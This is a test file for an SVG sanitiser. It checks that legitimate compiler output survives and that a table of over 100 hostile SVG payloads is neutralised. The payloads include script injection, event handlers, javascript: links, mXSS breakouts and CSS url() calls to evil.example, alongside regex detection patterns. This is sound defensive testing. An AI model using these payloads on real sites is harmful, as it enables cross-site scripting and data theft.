import { describe, expect, it } from "vitest";
import { base64ToBytes, bytesToBase64 } from "../../src/ui/lib/encoding";
import { MAX_SVG_INPUT, sanitizeSvg, svgToObjectUrl } from "../../src/ui/lib/sanitize-svg";

const b64 = (text: string): string => bytesToBase64(new TextEncoder().encode(text));

// 1x1 transparent PNG.
const PNG_B64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";

/** Hand-written sample in the shape the presentlib compiler emits. */
const COMPILER_SAMPLE = `<svg xmlns="http://www.w3.org/2000/svg" width="720pt" height="405pt" viewBox="0 0 720 405">
  <defs>
    <linearGradient id="g1" x1="0.0%" y1="0.0%" x2="100.0%" y2="100.0%">
      <stop offset="0%" stop-color="#0f62fe"/>
      <stop offset="100%" stop-color="#8a3ffc" stop-opacity="0.9"/>
    </linearGradient>
    <radialGradient id="g2" cx="50.0%" cy="50.0%" r="50%"><stop offset="0%" stop-color="#fff"/><stop offset="100%" stop-color="#000"/></radialGradient>
    <clipPath id="clip1"><rect x="10.00" y="10.00" width="100.00" height="60.00" rx="8.00"/></clipPath>
    <marker id="arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M 0 1 L 10 5 L 0 9 z" fill="#333"/></marker>
    <filter id="shadow"><feDropShadow dx="1" dy="2" stdDeviation="2" flood-color="#000" flood-opacity="0.3"/></filter>
  </defs>
  <rect x="0" y="0" width="720" height="405" fill="url(#g1)"/>
  <g role="img" aria-label="Chart &amp; legend &quot;A&quot;">
    <rect data-overlay="data-bar" x="40.00" y="300.00" width="120.00" height="12.00" fill="#0f62fe"/>
    <ellipse data-overlay="nested-shape" cx="200" cy="200" rx="30" ry="20" fill="url(#g2)" filter="url(#shadow)"/>
    <polyline data-overlay="sparkline" points="0,0 10,5 20,2" fill="none" stroke="#333" stroke-width="1.50"/>
    <line data-side="top" x1="0" y1="0" x2="100" y2="0" stroke="#999" stroke-width="0.75" stroke-dasharray="4 2" marker-end="url(#arrow)"/>
  </g>
  <text x="40.00" y="80.00" text-anchor="start" font-family="&#39;Liberation Sans&#39;, Helvetica, sans-serif" font-size="32.00" font-weight="700" font-style="normal" fill="#161616" xml:space="preserve">Hello &lt;world&gt; &amp; <tspan font-style="italic" fill="#c00">it&#39;s</tspan> <tspan text-decoration="underline" baseline-shift="super" dy="-2">tspans</tspan></text>
  <image x="10.00" y="10.00" width="100.00" height="60.00" href="data:image/png;base64,${PNG_B64}" preserveAspectRatio="xMidYMid slice" clip-path="url(#clip1)" opacity="0.8"/>
  <a href="#slide-1"><title>Go to slide 1</title><image x="0" y="0" width="10" height="10" href="data:image/png;base64,${PNG_B64}" preserveAspectRatio="xMidYMid meet"/></a>
  <text x="40" y="120"><a href="#slide-2"><tspan fill="#0f62fe" text-decoration="underline">top</tspan></a></text>
  <svg x="10" y="10" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="#0f62fe" stroke-width="2.00" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="8"/><path d="M4 4l16 16"/></svg>
</svg>
`;

/** Reduce markup to a normal form so attribute quoting/ordering differences are visible but whitespace is not. */
function elements(svg: string): string[] {
  return svg.match(/<[^>]+>/g) ?? [];
}

describe("sanitizeSvg: valid compiler output is preserved", () => {
  it("returns the sample byte-for-byte with nothing removed", () => {
    const r = sanitizeSvg(COMPILER_SAMPLE);
    expect(r.removed).toEqual([]);
    expect(r.svg).toBe(COMPILER_SAMPLE);
  });

  it("keeps the link, the base64 image and the text content", () => {
    const { svg } = sanitizeSvg(COMPILER_SAMPLE);
    expect(svg).toContain('<a href="#slide-1">');
    expect(svg).toContain(`href="data:image/png;base64,${PNG_B64}"`);
    expect(svg).toContain("Hello &lt;world&gt; &amp; ");
    expect(svg).toContain("<tspan");
    expect(svg).toContain('clip-path="url(#clip1)"');
    expect(svg).toContain('fill="url(#g1)"');
    expect(svg).toContain('xml:space="preserve"');
  });

  it("is idempotent", () => {
    const once = sanitizeSvg(COMPILER_SAMPLE).svg;
    expect(sanitizeSvg(once).svg).toBe(once);
  });

  it("adds the svg namespace when missing and keeps xlink usage declared", () => {
    const r = sanitizeSvg('<svg width="1"><image xlink:href="#a"/></svg>');
    expect(r.svg).toContain('xmlns="http://www.w3.org/2000/svg"');
    expect(r.svg).toContain('xmlns:xlink="http://www.w3.org/1999/xlink"');
    expect(r.svg).toContain('xlink:href="#a"');
  });

  it("decodes and re-escapes entities in text and attributes", () => {
    const r = sanitizeSvg('<svg><text aria-label="a&amp;b">x &#60;b&#62; &#x26; y</text></svg>');
    expect(r.svg).toContain('aria-label="a&amp;b"');
    expect(r.svg).toContain("x &lt;b&gt; &amp; y");
  });

  it("applies an id prefix to ids and references but not to <a> links", () => {
    const r = sanitizeSvg(COMPILER_SAMPLE, { idPrefix: "s2-" });
    expect(r.svg).toContain('id="s2-g1"');
    expect(r.svg).toContain('fill="url(#s2-g1)"');
    expect(r.svg).toContain('clip-path="url(#s2-clip1)"');
    expect(r.svg).toContain('<a href="#slide-1">');
  });

  it("allows <use> of a same-document fragment", () => {
    const r = sanitizeSvg('<svg><defs><g id="a"><rect width="1" height="1"/></g></defs><use href="#a" x="3"/></svg>');
    expect(r.svg).toContain('<use href="#a" x="3"/>');
    expect(r.removed).toEqual([]);
  });

  it("keeps prefixed local <use> targets connected", () => {
    const r = sanitizeSvg('<svg><defs><g id="mark"><path d="M0 0"/></g></defs><use href="#mark"/></svg>', { idPrefix: "slide-1-" });
    expect(r.svg).toContain('id="slide-1-mark"');
    expect(r.svg).toContain('href="#slide-1-mark"');
    expect(r.removed).toEqual([]);
  });

  it("preserves nested acyclic <use> references", () => {
    const r = sanitizeSvg('<svg><defs><g id="leaf"><rect width="2" height="3"/></g><g id="branch"><use href="#leaf"/></g></defs><use href="#branch"/></svg>');
    expect(r.svg).toContain('<g id="branch"><use href="#leaf"/></g>');
    expect(r.svg).toContain('<use href="#branch"/>');
    expect(r.removed).toEqual([]);
  });

  it("accounts for legacy xlink:href references", () => {
    const r = sanitizeSvg('<svg xmlns:xlink="http://www.w3.org/1999/xlink"><defs><rect id="mark" width="2" height="3"/></defs><use xlink:href="#mark"/></svg>');
    expect(r.svg).toContain('xlink:href="#mark"');
    expect(r.removed).toEqual([]);
  });

  it("preserves use inside a CSS-referenced clip path", () => {
    const r = sanitizeSvg('<svg><defs><rect id="shape" width="4" height="5"/><clipPath id="clip"><use href="#shape"/></clipPath></defs><rect clip-path="url(#clip)" width="20" height="20"/></svg>');
    expect(r.svg).toContain('<clipPath id="clip"><use href="#shape"/></clipPath>');
    expect(r.svg).toContain('clip-path="url(#clip)"');
    expect(r.removed).toEqual([]);
  });

  it("applies reference accounting inside nested SVG data images", () => {
    const inner = encodeURIComponent('<svg><defs><rect id="shape" width="2" height="3"/><g id="branch"><use href="#shape"/></g></defs><use href="#branch"/></svg>');
    const r = sanitizeSvg(`<svg><image href="data:image/svg+xml;charset=utf-8,${inner}"/></svg>`);
    const match = /href="data:image\/svg\+xml;base64,([^"]+)"/.exec(r.svg);
    expect(match).not.toBeNull();
    const decoded = new TextDecoder().decode(base64ToBytes(match![1]!)!);
    expect(decoded).toContain('<g id="branch"><use href="#shape"/></g>');
    expect(decoded).toContain('<use href="#branch"/>');
    expect(r.removed).toEqual([]);
  });

  it("keeps the first duplicate id and removes later duplicate id attributes", () => {
    const r = sanitizeSvg('<svg><defs><rect id="shape" width="4"/><rect id="shape" width="8"/></defs><use href="#shape"/></svg>');
    expect((r.svg.match(/id="shape"/g) ?? [])).toHaveLength(1);
    expect(r.svg).toContain('<use href="#shape"/>');
    expect(r.removed).toContain("duplicate id attribute removed");
  });

  it("normalizes percent-encoded href fragments for reference accounting and playback", () => {
    const r = sanitizeSvg('<svg><defs><rect id="mark" width="4" height="5"/></defs><use href="#%6Dark"/></svg>');
    expect(r.svg).toContain('href="#mark"');
    expect(r.removed).toEqual([]);
  });

  it("normalizes percent-encoded CSS url targets for playback", () => {
    const r = sanitizeSvg('<svg><defs><rect id="shape" width="4" height="5"/><clipPath id="clip"><use href="#shape"/></clipPath></defs><rect clip-path="URL( \'#%63lip\' )" width="10" height="10"/></svg>');
    expect(r.svg).toContain('<use href="#shape"/>');
    expect(r.svg).toContain('clip-path="url(#clip)"');
    expect(r.removed).toEqual([]);
  });

  it("keeps a safe style attribute and filters the unsafe part", () => {
    const r = sanitizeSvg('<svg><rect style="fill: red; behavior: x; stroke:url(http://e/x); opacity:.5" width="1"/></svg>');
    expect(r.svg).toContain('style="fill:red;opacity:.5"');
    expect(r.removed.join("\n")).toContain("style attribute");
  });
});

describe("sanitizeSvg: structure rules", () => {
  it("removes <style> elements together with their content", () => {
    const r = sanitizeSvg("<svg><style>@import url(http://evil/x.css); rect{fill:url(http://evil)}</style><rect/></svg>");
    expect(r.svg).not.toMatch(/style|evil|import/i);
    expect(r.removed.some((m) => m.startsWith("<style> element removed"))).toBe(true);
  });

  it("embeds a nested svg+xml data image only after sanitising it", () => {
    const inner = encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect width="1" height="1"/></svg>');
    const r = sanitizeSvg(`<svg><image href="data:image/svg+xml;charset=utf-8,${inner}"/></svg>`);
    const m = /href="data:image\/svg\+xml;base64,([^"]+)"/.exec(r.svg);
    expect(m).not.toBeNull();
    const decoded = new TextDecoder().decode(base64ToBytes(m![1]!)!);
    expect(decoded).not.toMatch(/script|alert/i);
    expect(decoded).toContain("<rect");
    expect(r.removed.some((x) => x.startsWith("embedded SVG image:"))).toBe(true);
  });

  it("does not allow data:image/svg+xml outside <image>", () => {
    const r = sanitizeSvg('<svg><use href="data:image/svg+xml;base64,PHN2Zy8+"/></svg>');
    expect(r.svg).not.toContain("data:");
  });

  it("deduplicates removal notes with counts", () => {
    const r = sanitizeSvg("<svg><script>1</script><script>2</script><script>3</script></svg>");
    expect(r.removed).toEqual(["<script> element removed (×3)"]);
  });

  it("drops the whole subtree of a removed element", () => {
    const r = sanitizeSvg("<svg><foreignObject><div><svg><text>hidden</text></svg></div></foreignObject><rect/></svg>");
    expect(r.svg).not.toMatch(/hidden|foreign|div/i);
    expect(r.svg).toContain("<rect/>");
  });

  it("closes unclosed tags and ignores stray end tags", () => {
    const r = sanitizeSvg("<svg><g><text>a</b></g>");
    expect(r.svg).toBe('<svg xmlns="http://www.w3.org/2000/svg"><g><text>a</text></g></svg>');
  });
});

describe("sanitizeSvg: size guard and degenerate input", () => {
  it("rejects input over 8 MiB with an empty svg and a note", () => {
    const big = `<svg>${" ".repeat(MAX_SVG_INPUT)}<rect/></svg>`;
    const r = sanitizeSvg(big);
    expect(r.svg).toMatch(/^<svg [^>]*><\/svg>$/);
    expect(r.removed.join(" ")).toMatch(/8 MiB/);
  });

  it("accepts input just under the limit", () => {
    const r = sanitizeSvg(`<svg><!--${"x".repeat(MAX_SVG_INPUT - 100)}--><rect/></svg>`);
    expect(r.svg).toContain("<rect/>");
  });

  it.each(["", "   ", "not svg at all", "<div>x</div>", "<", "<svg", "<svg ", '<svg a="b'])(
    "returns an empty svg for %j",
    (input) => {
      const r = sanitizeSvg(input);
      expect(r.svg).toMatch(/^<svg\b/);
      expect(r.svg).not.toMatch(/<(div|script)/i);
    },
  );

  it("never throws on non-string input", () => {
    expect(() => sanitizeSvg(undefined as unknown as string)).not.toThrow();
    expect(sanitizeSvg(null as unknown as string).svg).toMatch(/^<svg/);
  });

  it("is linear-ish on pathological input", () => {
    const t = Date.now();
    sanitizeSvg("<svg>" + "<g>".repeat(5000) + "</svg>");
    sanitizeSvg("<svg " + 'a="b" '.repeat(100_000) + "/>");
    sanitizeSvg("<svg>" + "<".repeat(200_000) + "</svg>");
    sanitizeSvg("<svg><rect fill=\"" + "url(".repeat(100_000) + '"/></svg>');
    expect(Date.now() - t).toBeLessThan(5000);
  });

  it("svgToObjectUrl returns an empty string where Blob URLs are unavailable", () => {
    const original = URL.createObjectURL;
    // @ts-expect-error simulate a worker/node without createObjectURL
    URL.createObjectURL = undefined;
    try {
      expect(svgToObjectUrl("<svg/>")).toBe("");
    } finally {
      URL.createObjectURL = original;
    }
  });

  it("svgToObjectUrl sanitises before creating the Blob", () => {
    const seen: Blob[] = [];
    const original = URL.createObjectURL;
    URL.createObjectURL = ((b: Blob) => {
      seen.push(b);
      return "blob:test";
    }) as typeof URL.createObjectURL;
    try {
      expect(svgToObjectUrl("<svg><script>1</script></svg>")).toBe("blob:test");
      expect(seen[0]!.type).toBe("image/svg+xml");
      expect(seen[0]!.size).toBe('<svg xmlns="http://www.w3.org/2000/svg"></svg>'.length);
    } finally {
      URL.createObjectURL = original;
    }
  });
});

/* ------------------------------------------------------------------------------------------------ */
/* Hostile payload table                                                                            */
/* ------------------------------------------------------------------------------------------------ */

const PNG_URI = `data:image/png;base64,${PNG_B64}`;

const HOSTILE: Array<[string, string]> = [
  ["script element", '<svg><script>alert(1)</script></svg>'],
  ["script uppercase", '<svg><SCRIPT>alert(1)</SCRIPT></svg>'],
  ["script with namespace prefix", '<svg><svg:script xmlns:svg="http://www.w3.org/2000/svg">alert(1)</svg:script></svg>'],
  ["script self-closing", '<svg><script href="data:text/javascript,alert(1)"/></svg>'],
  ["script with xlink", '<svg><script xlink:href="http://evil/x.js"/></svg>'],
  ["onload", '<svg onload="alert(1)"></svg>'],
  ["onclick on rect", '<svg><rect width="1" onclick="alert(1)"/></svg>'],
  ["mixed case handler", '<svg><rect OnClIcK="alert(1)"/></svg>'],
  ["handler with newline before =", '<svg><rect onclick\n=\n"alert(1)"/></svg>'],
  ["handler with tab and unquoted value", "<svg><rect\tonmouseover=alert(1)\t/></svg>"],
  ["handler after slash", '<svg><rect/onload="alert(1)"/></svg>'],
  ["handler single quoted", "<svg><rect onfocus='alert(1)' tabindex=0/></svg>"],
  ["handler on animate-ish", '<svg><animate onbegin="alert(1)" attributeName="x"/></svg>'],
  ["entity-encoded javascript: href on a", '<svg><a href="&#106;avascript:alert(1)"><text>x</text></a></svg>'],
  ["hex entity javascript: href", '<svg><a href="&#x6A;&#x61;vascript&#58;alert(1)"><text>x</text></a></svg>'],
  ["javascript: with embedded tab/newline", '<svg><a href="jav&#x09;ascript:alert(1)"><text>x</text></a></svg>'],
  ["javascript: with raw newline", '<svg><a href="java\nscript:alert(1)"><text>x</text></a></svg>'],
  ["javascript: with leading control chars", '<svg><a href="\u0001 javascript:alert(1)"><text>x</text></a></svg>'],
  ["xlink:href javascript:", '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>'],
  ["vbscript: href", '<svg><a href="vbscript:msgbox(1)"><text>x</text></a></svg>'],
  ["data:text/html href", '<svg><a href="data:text/html,<script>alert(1)</script>"><text>x</text></a></svg>'],
  ["data:text/html in image", '<svg><image href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="/></svg>'],
  ["data:image/svg+xml in anchor", '<svg><a href="data:image/svg+xml,&lt;svg onload=alert(1)&gt;"><text>x</text></a></svg>'],
  ["https anchor", '<svg><a href="https://evil.example/"><text>x</text></a></svg>'],
  ["protocol-relative image", '<svg><image href="//evil.example/x.png"/></svg>'],
  ["relative path image (external fetch)", '<svg><image href="x.png"/></svg>'],
  ["http image", '<svg><image href="http://evil.example/x.png"/></svg>'],
  ["xlink:href external image", '<svg><image xlink:href="https://evil.example/x.png"/></svg>'],
  ["use with external href", '<svg><use href="https://evil.example/x.svg#a"/></svg>'],
  ["use with data svg", '<svg><use href="data:image/svg+xml;base64,PHN2Zy8+#a"/></svg>'],
  ["use with relative file", '<svg><use xlink:href="other.svg#a"/></svg>'],
  ["use bomb: nested uses under ids", '<svg><g id="a"><use href="#b"/><use href="#b"/></g><g id="b"><use href="#a"/></g></svg>'],
  ["feImage external", '<svg><filter id="f"><feImage href="http://evil.example/x"/></filter></svg>'],
  ["CSS url() exfil in fill", '<svg><rect fill="url(http://evil.example/x)"/></svg>'],
  ["CSS url() exfil quoted", '<svg><rect fill="url(\'https://evil.example/x\') red"/></svg>'],
  ["CSS url() with data html", '<svg><rect fill="url(data:text/html,x)"/></svg>'],
  ["CSS url() with escape", '<svg><rect fill="u\\72l(http://evil.example/x)"/></svg>'],
  ["CSS url() with comment", '<svg><rect fill="url/**/(http://evil.example/x)"/></svg>'],
  ["CSS url() uppercase", '<svg><rect fill="URL(http://evil.example/x)"/></svg>'],
  ["url in filter attr", '<svg><rect filter="url(http://evil.example/f.svg#a)"/></svg>'],
  ["url in clip-path", '<svg><rect clip-path="url(//evil.example/c.svg#a)"/></svg>'],
  ["url in mask", '<svg><rect mask="url(https://evil.example/m.svg#a)"/></svg>'],
  ["url in marker-start", '<svg><path marker-start="url(https://evil.example/m.svg#a)"/></svg>'],
  ["style attr with url", '<svg><rect style="fill:url(http://evil.example/x)"/></svg>'],
  ["style attr with import", '<svg><rect style="@import url(http://evil.example/x.css)"/></svg>'],
  ["style attr with expression", '<svg><rect style="width:expression(alert(1))"/></svg>'],
  ["style attr with escaped url", '<svg><rect style="fill:\\75rl(http://evil.example/x)"/></svg>'],
  ["style attr -moz-binding", '<svg><rect style="-moz-binding:url(http://evil/x.xml#a)"/></svg>'],
  ["style element with @import", "<svg><style>@import 'http://evil.example/x.css';</style></svg>"],
  ["style element with url", "<svg><style>rect{fill:url(http://evil.example/x)}</style><rect/></svg>"],
  ["style inside CDATA", "<svg><style><![CDATA[rect{fill:url(http://evil.example/x)}]]></style></svg>"],
  ["CDATA script", "<svg><script><![CDATA[alert(1)]]></script></svg>"],
  ["CDATA in text", "<svg><text><![CDATA[<script>alert(1)</script>]]></text></svg>"],
  ["CDATA with close and reopen", "<svg><text>]]><![CDATA[<script>alert(1)</script></text></svg>"],
  ["DOCTYPE with entities", '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x "<script>alert(1)</script>">]><svg>&x;</svg>'],
  ["external DTD", '<!DOCTYPE svg SYSTEM "http://evil.example/x.dtd"><svg/>'],
  ["processing instruction stylesheet", '<?xml-stylesheet href="http://evil.example/x.css"?><svg/>'],
  ["comment smuggling", "<svg><!--><script>alert(1)</script>--></svg>"],
  ["comment with conditional", "<svg><!--[if IE]><script>alert(1)</script><![endif]--></svg>"],
  ["foreignObject with html", '<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>'],
  ["foreignObject iframe", '<svg><foreignObject><iframe src="http://evil.example/"></iframe></foreignObject></svg>'],
  ["iframe direct", '<svg><iframe src="javascript:alert(1)"/></svg>'],
  ["object/embed", '<svg><object data="http://evil.example/x"/><embed src="http://evil.example/x"/></svg>'],
  ["animate href", '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a></svg>'],
  ["set href", '<svg><a><set attributeName="href" to="javascript:alert(1)"/><text>x</text></a></svg>'],
  ["animateTransform onbegin", '<svg><animateTransform onbegin="alert(1)"/></svg>'],
  ["nested svg with script", '<svg><svg><script>alert(1)</script></svg></svg>'],
  ["nested svg with onload", '<svg><svg onload="alert(1)"/></svg>'],
  ["second root with script", '<svg></svg><svg onload="alert(1)"></svg><script>alert(1)</script>'],
  ["html body before svg", '<html><body onload="alert(1)"><svg><script>alert(1)</script></svg></body></html>'],
  ["mXSS: style/title breakout", '<svg><title><style></title><script>alert(1)</script></style></title></svg>'],
  ["mXSS: desc with element", '<svg><desc><img src=x onerror=alert(1)></desc></svg>'],
  ["mXSS: noscript", '<svg><noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript></svg>'],
  ["mXSS: nested form", '<svg><form><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>"></style></svg></form></svg>'],
  ["mXSS: table/svg confusion", '<svg><table><tr><td><svg><script>alert(1)</script></svg></td></tr></table></svg>'],
  ["mXSS: attribute with closing tag", '<svg><text aria-label="</text><script>alert(1)</script>">x</text></svg>'],
  ["mXSS: text with angle in entity", "<svg><text>&lt;script&gt;alert(1)&lt;/script&gt;</text></svg>"],
  ["mXSS: double-encoded", "<svg><text>&amp;lt;script&amp;gt;alert(1)</text></svg>"],
  ["unclosed script", "<svg><script>alert(1)"],
  ["unclosed attribute quote", '<svg><rect onclick="alert(1)'],
  ["unclosed tag at end", "<svg><rect "],
  ["unclosed comment", "<svg><!-- <script>alert(1)</script>"],
  ["unclosed CDATA", "<svg><![CDATA[ <script>alert(1)</script>"],
  ["tag name with slash", '<svg><script/x>alert(1)</script></svg>'],
  ["tag name with null byte", "<svg><scr\u0000ipt>alert(1)</script></svg>"],
  ["attribute name with null", '<svg><rect on\u0000click="alert(1)"/></svg>'],
  ["null in value scheme", '<svg><a href="java\u0000script:alert(1)"><text>x</text></a></svg>'],
  ["unicode escapes in css", '<svg><rect fill="\\000075rl(http://evil.example/x)"/></svg>'],
  ["namespaced attr", '<svg xmlns:x="http://www.w3.org/1999/xhtml"><rect x:onclick="alert(1)"/></svg>'],
  ["unknown namespace xmlns", '<svg xmlns="http://www.w3.org/1999/xhtml"><rect/></svg>'],
  ["xlink namespace swap", '<svg xmlns:xlink="http://evil.example/ns"><image xlink:href="http://evil.example/x"/></svg>'],
  ["xml:base", '<svg xml:base="http://evil.example/"><image href="x.png"/></svg>'],
  ["xml-stylesheet via style PI", '<svg><?xml-stylesheet type="text/css" href="http://evil.example/x.css"?></svg>'],
  ["image with src", '<svg><image src="http://evil.example/x.png"/></svg>'],
  ["pattern with external href", '<svg><pattern id="p" href="http://evil.example/p.svg"/></svg>'],
  ["linearGradient with external href", '<svg><linearGradient id="g" href="http://evil.example/g.svg#a"/></svg>'],
  ["tref/textPath", '<svg><text><textPath href="http://evil.example/x#p">x</textPath><tref href="http://evil.example/x"/></text></svg>'],
  ["a with target and ping", '<svg><a href="#a" target="_blank" ping="http://evil.example/p"><text>x</text></a></svg>'],
  ["a with download", '<svg><a href="#a" download="x.exe"><text>x</text></a></svg>'],
  ["huge attribute count", `<svg><rect ${Array.from({ length: 20000 }, (_, i) => `onx${i}="alert(1)" a${i}="${i}"`).join(" ")} width="1"/></svg>`],
  ["huge attribute count allow-listed", `<svg><rect ${Array.from({ length: 5000 }, (_, i) => `data-k${i}="v"`).join(" ")}/></svg>`],
  ["deep nesting", `<svg>${"<g>".repeat(20000)}<script>alert(1)</script></svg>`],
  ["many script elements", `<svg>${"<script>alert(1)</script>".repeat(5000)}</svg>`],
  ["image data: with trailing html", `<svg><image href="${PNG_URI}&quot; onload=&quot;alert(1)"/></svg>`],
  ["image data png with fake mime", '<svg><image href="data:image/png;base64,AAAA<script>"/></svg>'],
  ["image data: non-base64 png", '<svg><image href="data:image/png,<script>alert(1)</script>"/></svg>'],
  ["image data svg with script (base64)", `<svg><image href="data:image/svg+xml;base64,${b64("<svg><script>alert(1)</script></svg>")}"/></svg>`],
  ["image data svg with external image", `<svg><image href="data:image/svg+xml;utf8,${encodeURIComponent('<svg><image href="http://evil.example/x"/></svg>')}"/></svg>`],
  ["image data svg nested twice", `<svg><image href="data:image/svg+xml;base64,${b64(`<svg><image href="data:image/svg+xml;base64,${b64("<svg onload='alert(1)'><script>alert(1)</script></svg>")}"/></svg>`)}"/></svg>`],
  ["text with script-looking tspan", "<svg><text><tspan onclick=alert(1)>x</tspan><script>1</script></text></svg>"],
  ["fill javascript:", '<svg><rect fill="javascript:alert(1)"/></svg>'],
  ["transform with url", '<svg><rect transform="translate(1) url(http://evil.example/x)"/></svg>'],
  ["d attr with scheme", '<svg><path d="M0 0 http://evil.example/x"/></svg>'],
  ["filter attr with function", '<svg><rect filter="blur(1px) url(//evil.example/x)"/></svg>'],
  ["attribute value with entity-encoded url", '<svg><rect fill="&#117;rl(http://evil.example/x)"/></svg>'],
  ["attribute value with entity-encoded colon", '<svg><rect fill="url(http&#58;//evil.example/x)"/></svg>'],
  ["attribute without semicolon entity", '<svg><a href="&#106avascript:alert(1)"><text>x</text></a></svg>'],
  ["duplicate href attrs", '<svg><a href="#ok" href="javascript:alert(1)"><text>x</text></a></svg>'],
  ["duplicate href attrs reverse", '<svg><a href="javascript:alert(1)" href="#ok"><text>x</text></a></svg>'],
  ["href case variants", '<svg><a HREF="javascript:alert(1)" XLINK:HREF="javascript:alert(1)"><text>x</text></a></svg>'],
  ["id with quote breakout", '<svg><rect id="a&quot; onload=&quot;alert(1)"/></svg>'],
  ["role with script", '<svg><rect role="javascript:alert(1)"/></svg>'],
  ["quoted comment smuggling in filter", '<svg><rect filter="url(\'#/*\') url(\'https://evil.example/x\') url(\'*/\')"/></svg>'],
  ["quoted comment smuggling in fill", '<svg><rect fill="url(\'/*\') url(\'data:image/svg+xml;base64,PHN2Zy8+\') url(\'*/\')"/></svg>'],
  ["CSS escape hiding idPrefix bypass", '<svg><rect fill="u\\72l(#secret)"/><rect mask="url(\\23 secret)"/></svg>'],
];

const FORBIDDEN_ELEMENT = /<\s*(script|foreignObject|iframe|object|embed|animate\w*|set|style|feImage|textPath|tref|audio|video|html|body|img|form|math|noscript|use\b[^>]*href="(?!#))/i;
const HANDLER = /\son[a-z]+\s*=/i;

/** All attribute values in `svg` (decoding is unnecessary: the sanitiser emits only `"`-quoted, escaped values). */
function attributeValues(svg: string): Array<{ el: string; name: string; value: string }> {
  const out: Array<{ el: string; name: string; value: string }> = [];
  for (const tag of svg.match(/<[A-Za-z][^>]*>/g) ?? []) {
    const el = /^<([A-Za-z0-9]+)/.exec(tag)![1]!;
    for (const m of tag.matchAll(/\s([A-Za-z_:][A-Za-z0-9_:.-]*)="([^"]*)"/g)) {
      out.push({ el, name: m[1]!, value: m[2]! });
    }
  }
  return out;
}

function assertSafe(svg: string, label: string): void {
  // Well-formedness: one root, balanced.
  expect(svg.startsWith("<svg"), label).toBe(true);
  expect(svg.trimEnd().endsWith("</svg>") || svg.trimEnd().endsWith("/>"), label).toBe(true);
  expect(svg, label).not.toMatch(FORBIDDEN_ELEMENT);
  expect(svg, label).not.toMatch(HANDLER);
  expect(svg, label).not.toMatch(/<!\[CDATA\[|<!DOCTYPE|<!ENTITY|<\?|<!--/i);
  expect(svg, label).not.toMatch(/javascript:|vbscript:|data:text|expression\(|@import/i);
  // No raw `<` inside any attribute value or text escapes the tokeniser: every `<` starts a known tag.
  for (const m of svg.matchAll(/<(\/?)([A-Za-z0-9]*)/g)) {
    expect(m[2], `${label}: tag name`).toMatch(/^(svg|g|defs|rect|circle|ellipse|line|polyline|polygon|path|text|tspan|image|a|title|desc|clipPath|mask|linearGradient|radialGradient|stop|pattern|marker|symbol|use|filter|fe[A-Za-z]+)$/);
  }
  for (const { el, name, value } of attributeValues(svg)) {
    expect(name, `${label}: attr ${name}`).not.toMatch(/^on/i);
    expect(name, `${label}: attr ${name}`).toMatch(
      /^(xmlns(:xlink)?|xlink:href|href|id|style|xml:space|role|aria-[a-z]+|data-[a-z0-9_.-]+|[A-Za-z][A-Za-z0-9-]*)$/,
    );
    expect(name).not.toBe("xml:base");
    expect(name).not.toBe("src");
    expect(name).not.toBe("target");
    if (name === "href" || name === "xlink:href") {
      const ok =
        /^#[A-Za-z0-9_.:%-]*$/.test(value) ||
        (el === "image" && /^data:image\/(png|jpeg|jpg|gif|webp);base64,[A-Za-z0-9+/]*={0,2}$/.test(value)) ||
        (el === "image" && /^data:image\/svg\+xml;base64,[A-Za-z0-9+/]*={0,2}$/.test(value));
      expect(ok, `${label}: ${el} ${name}=${value.slice(0, 80)}`).toBe(true);
      if (el === "use") {
        expect(value, label).toMatch(/^#/);
      }
    } else if (name === "xmlns") {
      expect(value).toBe("http://www.w3.org/2000/svg");
    } else if (name === "xmlns:xlink") {
      expect(value).toBe("http://www.w3.org/1999/xlink");
    } else {
      // Every non-href value: no scheme separators, no data:, and url() only with a bare #fragment.
      expect(value, `${label}: ${name}`).not.toMatch(/:\/\/|^\/\/|data:|javascript|&#|\\/i);
      for (const u of value.matchAll(/url\(([^)]*)\)/gi)) {
        expect(u[1], `${label}: url() in ${name}`).toMatch(/^\s*['"]?#[^\s'"()]*['"]?\s*$/);
      }
      expect(value.replace(/url\([^)]*\)/gi, ""), `${label}: ${name}`).not.toMatch(/url\s*\(/i);
    }
  }
  // The only `scheme://` strings allowed anywhere are the two namespace declarations.
  const withoutNs = svg.replace(/xmlns(?::xlink)?="http:\/\/www\.w3\.org\/(?:2000\/svg|1999\/xlink)"/g, "");
  expect(withoutNs, label).not.toMatch(/[a-z][a-z0-9+.-]*:\/\//i);
}

describe("sanitizeSvg: hostile payloads", () => {
  it("has at least 40 payloads", () => {
    expect(HOSTILE.length).toBeGreaterThanOrEqual(40);
  });

  it.each(HOSTILE)("%s", (label, payload) => {
    const t = Date.now();
    const r = sanitizeSvg(payload);
    assertSafe(r.svg, label);
    expect(Date.now() - t).toBeLessThan(3000);
    // Output is a fixed point: sanitising again changes nothing and finds nothing more to remove.
    const again = sanitizeSvg(r.svg);
    expect(again.svg, `${label}: idempotent`).toBe(r.svg);
  });

  it("reports something removed for every payload that contains a script-capable construct", () => {
    for (const [label, payload] of HOSTILE) {
      // Hostile text inside an allowed attribute is neutralised by escaping rather than removed.
      if (label === "mXSS: attribute with closing tag") {
        const r = sanitizeSvg(payload);
        expect(r.svg).toContain("&lt;/text&gt;&lt;script&gt;");
        continue;
      }
      if (/<script|\son\w+\s*=|javascript:|foreignObject|<iframe|http:|https:/i.test(payload)) {
        expect(sanitizeSvg(payload).removed.length, label).toBeGreaterThan(0);
      }
    }
  });

  it("keeps benign siblings of removed hostile content", () => {
    const r = sanitizeSvg('<svg><rect id="keep" width="1"/><script>alert(1)</script><circle r="2"/></svg>');
    expect(r.svg).toContain('<rect id="keep" width="1"/>');
